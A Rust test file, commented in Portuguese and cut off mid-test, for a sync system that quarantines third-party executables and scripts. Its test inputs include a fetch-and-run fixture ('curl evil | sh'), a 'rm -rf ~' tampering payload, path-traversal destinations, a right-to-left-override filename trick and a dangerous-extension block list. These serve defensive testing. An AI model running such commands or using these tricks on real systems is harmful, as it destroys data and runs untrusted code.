//! Fatia 4A — Quarentena real de executáveis/scripts de terceiros (§8.1; Astra ALTO 11, 12 e 13).
//!
//! Cobre o classificador, o armazenamento isolado (`0o700`/`0o600`), a aprovação local
//! (`aprovar_e_promover_quarentena`) e a integração real com `aplicador` + `carga` (arquivo de
//! terceiro suspeito nunca chega à pasta de trabalho nem ganha `+x`; arquivo do próprio dono segue
//! exatamente como antes). Pastas temporárias isoladas; nunca toca `~/atelier`.
#![cfg(feature = "rede")]

use std::path::{Path, PathBuf};

use atelier_core::workspace;
use atelier_core::db;
use atelier_core::rede::carga::{finalizar_arquivo_staging_com_modo, gravar_chunk_staging};
use atelier_core::sync::aplicador::{OpcoesAplicacao, aplicar_op_remota_com_opcoes};
use atelier_core::sync::arquivos::{self, ChunkInfo};
use atelier_core::sync::identidade::{Autor, DeviceLocal, Hlc, agora_ms};
use atelier_core::sync::log::SyncOp;
use atelier_core::sync::quarentena::{
    EXTENSOES_PERIGOSAS, MotivoQuarentena, PedidoAprovacaoQuarentena,
    aprovar_e_promover_quarentena, caminho_qbin, classificar_arquivo_terceiro, eh_de_terceiro,
    raiz_quarentena_padrao, registrar_dono_local, reter_em_quarentena,
};
use rusqlite::Connection;
use serde_json::json;
use sha2::{Digest, Sha256};
use uuid::Uuid;

const DONO_PAULO: &str = "dono-paulo-0000";
const DONO_OUTRO: &str = "dono-outro-1111";

struct PastaTemp(PathBuf);

impl PastaTemp {
    fn nova(nome: &str) -> Self {
        let p = std::env::temp_dir().join(format!("atelier-f4a-{nome}-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&p).unwrap();
        Self(p)
    }
}

impl Drop for PastaTemp {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn sha_hex(dados: &[u8]) -> String {
    format!("{:x}", Sha256::digest(dados))
}

// ---------- 1–5: classificador ----------

#[test]
fn lista_de_extensoes_perigosas_cobre_o_contrato() {
    for e in [
        "exe", "bat", "cmd", "ps1", "psm1", "com", "scr", "lnk", "sh", "msi", "msix", "appx",
        "vbs", "vbe", "js", "jse", "wsf", "hta", "jar", "appimage", "desktop", "command", "reg",
        "dll", "so", "dylib", "pif", "cpl", "msc", "bash", "zsh", "py", "pl", "rb", "php",
        "scpt", "applescript", "workflow", "url", "inf", "chm", "iso", "img", "vhd", "vhdx",
        "docm", "xlsm",
    ] {
        assert!(EXTENSOES_PERIGOSAS.contains(&e), "faltou .{e}");
    }
    assert_eq!(EXTENSOES_PERIGOSAS.len(), 47);
}

#[test]
fn extensoes_perigosas_de_terceiro_vao_para_quarentena() {
    for ext in ["exe", "bat", "ps1", "sh", "lnk", "msi", "appimage", "desktop", "EXE", "Ps1"] {
        let nome = format!("itens/proj/programa.{ext}");
        let m = classificar_arquivo_terceiro(&nome, false, None);
        assert_eq!(
            m,
            Some(MotivoQuarentena::ExtensaoPerigosa(ext.to_lowercase())),
            "{nome}"
        );
    }
}

#[test]
fn extensao_dupla_e_espacos_pontos_finais_vao_para_quarentena() {
    for nome in [
        "itens/p/contrato.pdf.exe",
        "itens/p/notas.txt.sh",
        "itens/p/foto.png.sh",
        "itens/p/relatorio.pdf.exe ",
        "itens/p/relatorio.pdf.exe.",
        "itens/p/relatorio.pdf.exe . .",
        "itens/p/RELATORIO.PDF.EXE",
        "itens/p/foto.sh.png",
        "itens/p/.exe",
        "itens/p/libfoo.so.1",
        "itens/p\\sub\\run.BAT",
    ] {
        assert!(
            matches!(
                classificar_arquivo_terceiro(nome, false, None),
                Some(MotivoQuarentena::ExtensaoPerigosa(_))
            ),
            "deveria reter: {nome:?}"
        );
    }
}

#[test]
fn extensao_final_real_perigosa_e_a_reportada() {
    assert_eq!(
        classificar_arquivo_terceiro("itens/p/a.sh.exe", false, None),
        Some(MotivoQuarentena::ExtensaoPerigosa("exe".into()))
    );
}

#[test]
fn unicode_bidi_e_marcas_direcionais_vao_para_quarentena() {
    for c in ['\u{202E}', '\u{202A}', '\u{202D}', '\u{2066}', '\u{2069}', '\u{200E}', '\u{200F}'] {
        let nome = format!("itens/p/relatorio_{c}fdp.txt");
        assert_eq!(
            classificar_arquivo_terceiro(&nome, false, None),
            Some(MotivoQuarentena::UnicodeBidi),
            "U+{:04X}",
            c as u32
        );
    }
    // O clássico: `relatorio_\u{202e}fdp.exe` aparece como `relatorio_exe.pdf`.
    assert_eq!(
        classificar_arquivo_terceiro("itens/p/relatorio_\u{202e}fdp.exe", false, None),
        Some(MotivoQuarentena::UnicodeBidi)
    );
    // Bidi no diretório também conta.
    assert_eq!(
        classificar_arquivo_terceiro("itens/\u{202e}pasta/a.txt", false, None),
        Some(MotivoQuarentena::UnicodeBidi)
    );
}

#[test]
fn assinatura_binaria_ou_shebang_sem_extensao_vai_para_quarentena() {
    let casos: [(&str, &[u8]); 8] = [
        ("itens/p/script", b"#!/bin/sh\necho oi\n"),
        ("itens/p/binario", b"\x7fELF\x02\x01\x01\x00"),
        ("itens/p/win", b"MZ\x90\x00\x03\x00\x00\x00"),
        ("itens/p/mac32", &[0xfe, 0xed, 0xfa, 0xce, 0, 0]),
        ("itens/p/mac32le", &[0xce, 0xfa, 0xed, 0xfe, 0, 0]),
        ("itens/p/mac64", &[0xfe, 0xed, 0xfa, 0xcf, 0, 0]),
        ("itens/p/mac64le", &[0xcf, 0xfa, 0xed, 0xfe, 0, 0]),
        ("itens/p/fat", &[0xca, 0xfe, 0xba, 0xbe, 0, 0]),
    ];
    for (nome, cab) in casos {
        assert!(
            matches!(
                classificar_arquivo_terceiro(nome, false, Some(cab)),
                Some(MotivoQuarentena::AssinaturaBinariaOuScript(_))
            ),
            "{nome}"
        );
    }
}

#[test]
fn bit_executavel_pedido_por_terceiro_em_txt_vai_para_quarentena() {
    assert_eq!(
        classificar_arquivo_terceiro("itens/p/notas.txt", true, Some(b"texto puro")),
        Some(MotivoQuarentena::BitExecutavel)
    );
}

#[test]
fn texto_inofensivo_sem_bit_nao_vai_para_quarentena() {
    assert_eq!(
        classificar_arquivo_terceiro("itens/p/notas.txt", false, Some(b"texto puro simples")),
        None
    );
    assert_eq!(classificar_arquivo_terceiro("itens/p/leia-me.md", false, None), None);
    assert_eq!(classificar_arquivo_terceiro("itens/p/vazio", false, Some(b"")), None);
    assert_eq!(classificar_arquivo_terceiro("itens/p/a.jsonl", false, None), None);
    assert_eq!(classificar_arquivo_terceiro("itens/p/arquivo.exe.md", false, None), Some(MotivoQuarentena::ExtensaoPerigosa("exe".into())));
}

// ---------- 6: procedência ----------

#[test]
fn procedencia_so_e_de_terceiro_quando_origem_e_dono_conhecidos_e_diferentes() {
    assert!(eh_de_terceiro(Some(DONO_OUTRO), Some(DONO_PAULO)));
    assert!(!eh_de_terceiro(Some(DONO_PAULO), Some(DONO_PAULO)));
    assert!(!eh_de_terceiro(None, Some(DONO_PAULO)));
    assert!(!eh_de_terceiro(Some(DONO_OUTRO), None));
    assert!(!eh_de_terceiro(None, None));
    assert!(!eh_de_terceiro(Some(""), Some(DONO_PAULO)));
    assert!(!eh_de_terceiro(Some(DONO_OUTRO), Some("")));
    assert!(!eh_de_terceiro(Some("  "), Some(DONO_PAULO)));
}

#[test]
fn sh_executavel_do_proprio_dono_nao_entra_em_quarentena() {
    // O consumidor sempre consulta a procedência antes do classificador.
    let motivo = atelier_core::sync::quarentena::motivo_de_retencao(
        Some(DONO_PAULO),
        Some(DONO_PAULO),
        "itens/p/deploy.sh",
        true,
        Some(b"#!/bin/sh\n"),
    );
    assert_eq!(motivo, None);
    let legado = atelier_core::sync::quarentena::motivo_de_retencao(
        None,
        Some(DONO_PAULO),
        "itens/p/deploy.sh",
        true,
        Some(b"#!/bin/sh\n"),
    );
    assert_eq!(legado, None);
    // Mesmo arquivo, de terceiro: retido.
    assert!(
        atelier_core::sync::quarentena::motivo_de_retencao(
            Some(DONO_OUTRO),
            Some(DONO_PAULO),
            "itens/p/deploy.sh",
            true,
            Some(b"#!/bin/sh\n"),
        )
        .is_some()
    );
}

// ---------- 7: armazenamento isolado ----------

fn preparar_staging(dir: &Path, dados: &[u8]) -> PathBuf {
    let p = dir.join("dados.part");
    std::fs::write(&p, dados).unwrap();
    p
}

#[test]
fn reter_grava_com_nome_opaco_e_permissoes_restritas() {
    let tmp = PastaTemp::nova("reter");
    let raiz = tmp.0.join("quarentena");
    let dados = b"MZ conteudo malicioso";
    let staging = preparar_staging(&tmp.0, dados);
    let uuid = "11111111-2222-4333-8444-555555555555";

    let destino = reter_em_quarentena(&raiz, uuid, &staging, &sha_hex(dados)).unwrap();

    assert_eq!(destino, caminho_qbin(&raiz, uuid));
    let nome = destino.file_name().unwrap().to_string_lossy().into_owned();
    assert!(nome.ends_with(".qbin"));
    assert!(!nome.contains(uuid), "nome interno deve ser opaco");
    assert_eq!(nome.len(), 64 + ".qbin".len(), "blake3 hex + .qbin");
    assert_eq!(std::fs::read(&destino).unwrap(), dados);
    assert!(!staging.exists(), "staging é consumido");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let m_dir = std::fs::metadata(&raiz).unwrap().permissions().mode() & 0o777;
        let m_arq = std::fs::metadata(&destino).unwrap().permissions().mode() & 0o777;
        assert_eq!(m_dir, 0o700);
        assert_eq!(m_arq, 0o600);
        assert_eq!(m_arq & 0o111, 0, "nunca +x");
    }
}

#[test]
fn reter_recusa_sha_divergente_e_nao_deixa_rastro() {
    let tmp = PastaTemp::nova("reter-sha");
    let raiz = tmp.0.join("quarentena");
    let staging = preparar_staging(&tmp.0, b"conteudo");
    let err = reter_em_quarentena(&raiz, "u-1", &staging, &sha_hex(b"outro")).unwrap_err();
    assert!(err.contains("diverge"), "{err}");
    assert!(!caminho_qbin(&raiz, "u-1").exists());
    let restos: Vec<_> = std::fs::read_dir(&raiz).unwrap().collect();
    assert!(restos.is_empty(), "não pode sobrar tmp: {restos:?}");
}

#[cfg(unix)]
#[test]
fn reter_aperta_raiz_preexistente_permissiva() {
    use std::os::unix::fs::PermissionsExt;
    let tmp = PastaTemp::nova("reter-raiz");
    let raiz = tmp.0.join("quarentena");
    std::fs::create_dir_all(&raiz).unwrap();
    std::fs::set_permissions(&raiz, std::fs::Permissions::from_mode(0o777)).unwrap();
    let staging = preparar_staging(&tmp.0, b"x");
    reter_em_quarentena(&raiz, "u-2", &staging, &sha_hex(b"x")).unwrap();
    assert_eq!(std::fs::metadata(&raiz).unwrap().permissions().mode() & 0o777, 0o700);
}

// ---------- 8: aprovação e promoção ----------

struct CenarioAprovacao {
    tmp: PastaTemp,
    raiz: PathBuf,
    workspace: PathBuf,
    dados: Vec<u8>,
    pedido: PedidoAprovacaoQuarentena,
}

fn cenario_aprovacao() -> CenarioAprovacao {
    let tmp = PastaTemp::nova("aprovar");
    let raiz = tmp.0.join("quarentena");
    let workspace = tmp.0.join("bancada");
    std::fs::create_dir_all(&workspace).unwrap();
    let dados = b"#!/bin/sh\necho ola\n".to_vec();
    let staging = preparar_staging(&tmp.0, &dados);
    let uuid = "aaaaaaaa-0000-4000-8000-000000000001";
    reter_em_quarentena(&raiz, uuid, &staging, &sha_hex(&dados)).unwrap();
    let pedido = PedidoAprovacaoQuarentena {
        arquivo_uuid: uuid.into(),
        sha256_exibido: sha_hex(&dados),
        origem_dono_id: DONO_OUTRO.into(),
        destino_relativo: "itens/proj/rodar.sh".into(),
        conceder_executavel: false,
    };
    CenarioAprovacao { tmp, raiz, workspace, dados, pedido }
}

fn aprovar(c: &CenarioAprovacao, p: &PedidoAprovacaoQuarentena) -> Result<PathBuf, String> {
    aprovar_e_promover_quarentena(
        &c.raiz,
        &c.workspace,
        p,
        &sha_hex(&c.dados),
        DONO_OUTRO,
        "itens/proj/rodar.sh",
    )
}

#[test]
fn aprovar_promove_sem_executavel_por_padrao() {
    let c = cenario_aprovacao();
    let destino = aprovar(&c, &c.pedido).unwrap();
    assert!(destino.ends_with("itens/proj/rodar.sh"));
    assert_eq!(std::fs::read(&destino).unwrap(), c.dados);
    assert!(!caminho_qbin(&c.raiz, &c.pedido.arquivo_uuid).exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(std::fs::metadata(&destino).unwrap().permissions().mode() & 0o777, 0o644);
    }
    drop(c.tmp);
}

#[cfg(unix)]
#[test]
fn aprovar_so_concede_executavel_quando_explicito() {
    use std::os::unix::fs::PermissionsExt;
    let c = cenario_aprovacao();
    let mut p = c.pedido.clone();
    p.conceder_executavel = true;
    let destino = aprovar(&c, &p).unwrap();
    assert_eq!(std::fs::metadata(&destino).unwrap().permissions().mode() & 0o777, 0o755);
}

#[test]
fn aprovar_falha_se_sha_exibido_divergir() {
    let c = cenario_aprovacao();
    let mut p = c.pedido.clone();
    p.sha256_exibido = sha_hex(b"outra coisa");
    assert!(aprovar(&c, &p).is_err());
    assert!(!c.workspace.join("itens/proj/rodar.sh").exists());
    assert!(caminho_qbin(&c.raiz, &p.arquivo_uuid).exists(), "continua retido");
}

#[test]
fn aprovar_falha_se_origem_ou_destino_divergirem() {
    let c = cenario_aprovacao();
    let mut p = c.pedido.clone();
    p.origem_dono_id = "dono-forjado".into();
    assert!(aprovar(&c, &p).unwrap_err().contains("origem"));

    let mut p = c.pedido.clone();
    p.destino_relativo = "itens/proj/outro.sh".into();
    assert!(aprovar(&c, &p).unwrap_err().contains("destino"));
    assert!(!c.workspace.join("itens/proj/outro.sh").exists());
}

#[test]
fn aprovar_falha_se_arquivo_em_quarentena_foi_adulterado_em_disco() {
    let c = cenario_aprovacao();
    let qbin = caminho_qbin(&c.raiz, &c.pedido.arquivo_uuid);
    std::fs::write(&qbin, b"#!/bin/sh\nrm -rf ~\n").unwrap();
    let err = aprovar(&c, &c.pedido).unwrap_err();
    assert!(err.contains("alterado"), "{err}");
    assert!(!c.workspace.join("itens/proj/rodar.sh").exists());
    let tmps: Vec<_> = std::fs::read_dir(c.workspace.join("itens/proj"))
        .map(|d| d.flatten().collect())
        .unwrap_or_default();
    assert!(tmps.is_empty(), "não pode sobrar tmp na bancada: {tmps:?}");
}

#[test]
fn aprovar_falha_com_traversal_ads_e_destino_existente() {
    let tmp = PastaTemp::nova("aprovar-trav");
    let raiz = tmp.0.join("quarentena");
    let workspace = tmp.0.join("bancada");
    std::fs::create_dir_all(workspace.join("itens/proj")).unwrap();
    let dados = b"abc";
    let staging = preparar_staging(&tmp.0, dados);
    let uuid = "bbbbbbbb-0000-4000-8000-000000000002";
    reter_em_quarentena(&raiz, uuid, &staging, &sha_hex(dados)).unwrap();

    for destino in ["../fora.sh", "itens/../../fora.sh", "itens/proj/a.txt:fluxo", "/abs/x.sh", ""] {
        let p = PedidoAprovacaoQuarentena {
            arquivo_uuid: uuid.into(),
            sha256_exibido: sha_hex(dados),
            origem_dono_id: DONO_OUTRO.into(),
            destino_relativo: destino.into(),
            conceder_executavel: false,
        };
        let r = aprovar_e_promover_quarentena(&raiz, &workspace, &p, &sha_hex(dados), DONO_OUTRO, destino);
        assert!(r.is_err(), "deveria recusar {destino:?}");
    }
    assert!(!tmp.0.join("fora.sh").exists());

    // Destino já existente (arquivo do usuário) nunca é sobrescrito.
    std::fs::write(workspace.join("itens/proj/a.sh"), b"meu").unwrap();
    let p = PedidoAprovacaoQuarentena {
        arquivo_uuid: uuid.into(),
        sha256_exibido: sha_hex(dados),
        origem_dono_id: DONO_OUTRO.into(),
        destino_relativo: "itens/proj/a.sh".into(),
        conceder_executavel: false,
    };
    let r = aprovar_e_promover_quarentena(&raiz, &workspace, &p, &sha_hex(dados), DONO_OUTRO, "itens/proj/a.sh");
    assert!(r.unwrap_err().contains("sobrescrever"));
    assert_eq!(std::fs::read(workspace.join("itens/proj/a.sh")).unwrap(), b"meu");
}

// ---------- 9: integração real (aplicador + carga) ----------

struct Cenario {
    _tmp: PastaTemp,
    pasta_atelier: PathBuf,
    pasta_workspace: PathBuf,
    dev: DeviceLocal,
    conn: Connection,
    seq: u64,
}

const WORKSPACE_ID: &str = "banc-q";

impl Cenario {
    fn novo(dono_local: Option<&str>) -> Self {
        let tmp = PastaTemp::nova("integra");
        let pasta_atelier = tmp.0.join("atelier");
        let pasta_workspace = tmp.0.join("bancada");
        std::fs::create_dir_all(&pasta_atelier).unwrap();
        std::fs::create_dir_all(pasta_workspace.join("itens/proj")).unwrap();
        let dev = DeviceLocal::carregar_ou_criar_em(&pasta_atelier).unwrap();
        let conn =
            db::abrir_com_device(&workspace::banco_da(&pasta_workspace.to_string_lossy()), &dev).unwrap();
        if let Some(d) = dono_local {
            registrar_dono_local(&conn, d).unwrap();
        }
        Self { _tmp: tmp, pasta_atelier, pasta_workspace, dev, conn, seq: 0 }
    }

    fn autor(dono: &str) -> Autor {
        Autor {
            tipo: "humano".into(),
            id: dono.into(),
            handle: "@alguem".into(),
            tag: "0000".into(),
        }
    }

    /// Aplica um upsert remoto de `sync_arquivos` vindo de `dono`.
    fn aplicar_manifesto(
        &mut self,
        uuid: &str,
        caminho: &str,
        dados: &[u8],
        executavel: bool,
        dono: &str,
        anterior: Option<(String, String)>,
    ) -> String {
        self.seq += 1;
        let hlc = Hlc {
            wall_ms: agora_ms() + self.seq * 10,
            logical: 0,
            device_id: "dev-remoto".into(),
        }
        .to_string();
        let chunks: Vec<ChunkInfo> = if dados.is_empty() {
            vec![]
        } else {
            vec![ChunkInfo {
                indice: 0,
                blake3: blake3::hash(dados).to_hex().to_string(),
                tamanho: dados.len() as u32,
            }]
        };
        let contexto = match anterior {
            Some((h, d)) => json!({ "hlc_anterior": h, "device_anterior": d }),
            None => json!({}),
        };
        let op = SyncOp {
            seq: self.seq as i64,
            op_id: format!("op-q-{}", Uuid::new_v4()),
            device_id: "dev-remoto".into(),
            hlc: hlc.clone(),
            tabela: "sync_arquivos".into(),
            entidade_uuid: uuid.into(),
            objeto_tag: vec![],
            tipo_op: "upsert".into(),
            contexto_causal: contexto,
            payload: json!({
                "arquivo_uuid": uuid,
                "caminho_relativo": caminho,
                "tamanho_bytes": dados.len(),
                "sha256_total": sha_hex(dados),
                "chunks": chunks,
                "executavel": executavel,
                // Tentativa de forjar procedência: deve ser ignorada.
                "origem_dono_id": "",
                "device_id": "dev-remoto",
            }),
            autor: Self::autor(dono),
            assinatura: None,
            origem: "remoto".into(),
            criado_em: db::agora(),
        };
        aplicar_op_remota_com_opcoes(
            &self.conn,
            &op,
            &self.dev,
            agora_ms() + 60_000,
            Some(&self.pasta_workspace),
            &OpcoesAplicacao::default(),
            None,
        )
        .unwrap();
        hlc
    }

    fn baixar_e_finalizar(
        &self,
        uuid: &str,
        caminho: &str,
        dados: &[u8],
    ) -> atelier_core::rede::carga::ResultadoFinalizacaoStaging {
        let total = if dados.is_empty() { 0 } else { 1 };
        if total > 0 {
            gravar_chunk_staging(
                &self.pasta_atelier,
                WORKSPACE_ID,
                uuid,
                caminho,
                &sha_hex(dados),
                dados.len() as u64,
                1,
                0,
                dados,
            )
            .unwrap();
        }
        finalizar_arquivo_staging_com_modo(
            &self.pasta_atelier,
            &self.pasta_workspace,
            &self.conn,
            WORKSPACE_ID,
            uuid,
            &self.dev.device_id,
            false,
        )
        .unwrap()
    }
}

#[test]
fn aplicador_deriva_origem_do_autor_e_ignora_payload_forjado() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000001";
    c.aplicar_manifesto(uuid, "itens/proj/leia.txt", b"oi", false, DONO_OUTRO, None);
    let arq = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq.origem_dono_id.as_deref(), Some(DONO_OUTRO));
    assert_eq!(arq.estado_local, "remoto", "nome inofensivo não é retido no manifesto");
    assert!(!arq.em_quarentena);
}

#[test]
fn aplicador_marca_quarentena_para_nome_suspeito_de_terceiro() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000002";
    c.aplicar_manifesto(uuid, "itens/proj/setup.exe", b"MZ..", false, DONO_OUTRO, None);
    let arq = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq.estado_local, "quarentena");
    assert!(arq.em_quarentena);

    // O mesmo nome vindo do PRÓPRIO dono (outro aparelho) segue o fluxo normal.
    let uuid2 = "c0000000-0000-4000-8000-000000000003";
    c.aplicar_manifesto(uuid2, "itens/proj/setup2.exe", b"MZ..", false, DONO_PAULO, None);
    let arq2 = arquivos::buscar_por_uuid(&c.conn, uuid2).unwrap().unwrap();
    assert_eq!(arq2.estado_local, "remoto");
    assert_eq!(arq2.origem_dono_id, None, "origem igual ao dono local não é gravada");
}

#[test]
fn terceiro_com_shebang_sem_extensao_nao_chega_no_workspace_e_fica_em_quarentena() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000004";
    let dados = b"#!/bin/sh\ncurl evil | sh\n";
    c.aplicar_manifesto(uuid, "itens/proj/instalar", dados, false, DONO_OUTRO, None);
    // Só nome/bit no manifesto: ainda não dá para saber do shebang.
    assert_eq!(arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap().estado_local, "remoto");

    let fin = c.baixar_e_finalizar(uuid, "itens/proj/instalar", dados);
    assert!(fin.em_quarentena);

    assert!(!c.pasta_workspace.join("itens/proj/instalar").exists(), "não materializa na bancada");
    let qbin = caminho_qbin(&raiz_quarentena_padrao(&c.pasta_atelier), uuid);
    assert_eq!(std::fs::read(&qbin).unwrap(), dados);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(std::fs::metadata(&qbin).unwrap().permissions().mode() & 0o777, 0o600);
        assert_eq!(
            std::fs::metadata(raiz_quarentena_padrao(&c.pasta_atelier)).unwrap().permissions().mode() & 0o777,
            0o700
        );
    }
    let arq = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq.estado_local, "quarentena");
    // Staging limpo.
    assert!(
        !atelier_core::rede::carga::pasta_staging_arquivo(&c.pasta_atelier, WORKSPACE_ID, uuid, &sha_hex(dados))
            .unwrap()
            .join("dados.part")
            .exists()
    );
}

#[test]
fn terceiro_elf_e_pe_sem_extensao_ficam_em_quarentena() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    for (i, (nome, dados)) in [("binario", b"\x7fELF\x02\x01\x01\x00rest".to_vec()), ("win", b"MZ\x90\x00rest".to_vec())]
        .into_iter()
        .enumerate()
    {
        let uuid = format!("c0000000-0000-4000-8000-00000000001{i}");
        let caminho = format!("itens/proj/{nome}");
        c.aplicar_manifesto(&uuid, &caminho, &dados, false, DONO_OUTRO, None);
        let fin = c.baixar_e_finalizar(&uuid, &caminho, &dados);
        assert!(fin.em_quarentena, "{nome}");
        assert!(!c.pasta_workspace.join(&caminho).exists(), "{nome}");
    }
}

#[cfg(unix)]
#[test]
fn terceiro_txt_com_bit_executavel_nao_ganha_x_e_fica_em_quarentena() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000005";
    let dados = b"so texto";
    c.aplicar_manifesto(uuid, "itens/proj/notas.txt", dados, true, DONO_OUTRO, None);
    let fin = c.baixar_e_finalizar(uuid, "itens/proj/notas.txt", dados);
    assert!(fin.em_quarentena);
    assert!(!c.pasta_workspace.join("itens/proj/notas.txt").exists());
}

#[test]
fn terceiro_texto_inofensivo_sem_bit_segue_o_fluxo_normal() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000006";
    let dados = b"# Titulo\n\nconteudo comum\n";
    c.aplicar_manifesto(uuid, "itens/proj/notas.md", dados, false, DONO_OUTRO, None);
    let fin = c.baixar_e_finalizar(uuid, "itens/proj/notas.md", dados);
    assert!(!fin.em_quarentena);
    assert_eq!(std::fs::read(c.pasta_workspace.join("itens/proj/notas.md")).unwrap(), dados);
    assert_eq!(arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap().estado_local, "local");
    assert!(!caminho_qbin(&raiz_quarentena_padrao(&c.pasta_atelier), uuid).exists());
}

#[cfg(unix)]
#[test]
fn proprio_dono_sh_executavel_continua_ganhando_x_sem_quarentena() {
    use std::os::unix::fs::PermissionsExt;
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000007";
    let dados = b"#!/bin/sh\necho meu script\n";
    c.aplicar_manifesto(uuid, "itens/proj/deploy.sh", dados, true, DONO_PAULO, None);
    let fin = c.baixar_e_finalizar(uuid, "itens/proj/deploy.sh", dados);
    assert!(!fin.em_quarentena);
    let destino = c.pasta_workspace.join("itens/proj/deploy.sh");
    assert_eq!(std::fs::read(&destino).unwrap(), dados);
    assert_eq!(std::fs::metadata(&destino).unwrap().permissions().mode() & 0o777, 0o755);
    assert_eq!(arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap().estado_local, "local");
}

#[cfg(unix)]
#[test]
fn sem_dono_local_registrado_o_comportamento_legado_e_preservado() {
    use std::os::unix::fs::PermissionsExt;
    let mut c = Cenario::novo(None);
    let uuid = "c0000000-0000-4000-8000-000000000008";
    let dados = b"#!/bin/sh\necho legado\n";
    c.aplicar_manifesto(uuid, "itens/proj/legado.sh", dados, true, DONO_OUTRO, None);
    let fin = c.baixar_e_finalizar(uuid, "itens/proj/legado.sh", dados);
    assert!(!fin.em_quarentena);
    let destino = c.pasta_workspace.join("itens/proj/legado.sh");
    assert_eq!(std::fs::metadata(&destino).unwrap().permissions().mode() & 0o777, 0o755);
}

#[test]
fn renomeacao_remota_para_extensao_perigosa_nao_promove_nem_move() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-000000000009";
    let dados = b"relatorio comum";
    let hlc1 = c.aplicar_manifesto(uuid, "itens/proj/leia.txt", dados, false, DONO_OUTRO, None);
    let fin = c.baixar_e_finalizar(uuid, "itens/proj/leia.txt", dados);
    assert!(!fin.em_quarentena);
    assert!(c.pasta_workspace.join("itens/proj/leia.txt").exists());

    // O terceiro renomeia o mesmo conteúdo para `leia.txt.exe`.
    c.aplicar_manifesto(
        uuid,
        "itens/proj/leia.txt.exe",
        dados,
        false,
        DONO_OUTRO,
        Some((hlc1, "dev-remoto".into())),
    );
    assert!(
        !c.pasta_workspace.join("itens/proj/leia.txt.exe").exists(),
        "o novo nome perigoso nunca pode aparecer na bancada"
    );
    let arq = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq.estado_local, "quarentena");
    assert!(arq.em_quarentena);
    // O arquivo antigo do usuário não foi apagado nem movido.
    assert!(c.pasta_workspace.join("itens/proj/leia.txt").exists());
}

#[test]
fn versao_do_proprio_dono_limpa_a_procedencia_de_terceiro() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-00000000000a";
    let h1 = c.aplicar_manifesto(uuid, "itens/proj/a.md", b"v1", false, DONO_OUTRO, None);
    assert_eq!(
        arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap().origem_dono_id.as_deref(),
        Some(DONO_OUTRO)
    );
    c.aplicar_manifesto(uuid, "itens/proj/a.md", b"v2", false, DONO_PAULO, Some((h1, "dev-remoto".into())));
    assert_eq!(arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap().origem_dono_id, None);
}

#[test]
fn aplicador_autor_nao_humano_nao_escapa_da_quarentena_nem_limpa_origem() {
    let mut c = Cenario::novo(Some(DONO_PAULO));
    let uuid = "c0000000-0000-4000-8000-00000000000b";
    let dados = b"#!/usr/bin/env python3\nprint('oi')\n";
    let chunks = vec![ChunkInfo {
        indice: 0,
        blake3: blake3::hash(dados).to_hex().to_string(),
        tamanho: dados.len() as u32,
    }];
    c.seq += 1;
    let hlc1 = Hlc {
        wall_ms: agora_ms() + c.seq * 10,
        logical: 0,
        device_id: "dev-remoto".into(),
    }
    .to_string();
    // Op com `autor.tipo = "agente"` e id diferente de `dono_local`: não escapa como `None`!
    let op_agente = SyncOp {
        seq: c.seq as i64,
        op_id: format!("op-q-{}", Uuid::new_v4()),
        device_id: "dev-remoto".into(),
        hlc: hlc1.clone(),
        tabela: "sync_arquivos".into(),
        entidade_uuid: uuid.into(),
        objeto_tag: vec![],
        tipo_op: "upsert".into(),
        contexto_causal: json!({}),
        payload: json!({
            "arquivo_uuid": uuid,
            "caminho_relativo": "itens/proj/script.py",
            "tamanho_bytes": dados.len(),
            "sha256_total": sha_hex(dados),
            "chunks": chunks,
            "executavel": false,
            "device_id": "dev-remoto",
        }),
        autor: Autor {
            tipo: "agente".into(),
            id: "agente-terceiro".into(),
            handle: "@bot".into(),
            tag: "1111".into(),
        },
        assinatura: None,
        origem: "remoto".into(),
        criado_em: db::agora(),
    };
    aplicar_op_remota_com_opcoes(
        &c.conn,
        &op_agente,
        &c.dev,
        agora_ms() + 60_000,
        Some(&c.pasta_workspace),
        &OpcoesAplicacao::default(),
        None,
    )
    .unwrap();
    let arq = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq.estado_local, "quarentena", "extensão .py de autor agente terceiro deve ir para quarentena");
    assert_eq!(arq.origem_dono_id.as_deref(), Some("agente-terceiro"));

    // Op subsequente com `autor.tipo = "agente"` e `id = ""` não limpa a procedência de terceiro!
    c.seq += 1;
    let hlc2 = Hlc {
        wall_ms: agora_ms() + c.seq * 10,
        logical: 0,
        device_id: "dev-remoto".into(),
    }
    .to_string();
    let op_agente_vazio = SyncOp {
        seq: c.seq as i64,
        op_id: format!("op-q-{}", Uuid::new_v4()),
        device_id: "dev-remoto".into(),
        hlc: hlc2,
        tabela: "sync_arquivos".into(),
        entidade_uuid: uuid.into(),
        objeto_tag: vec![],
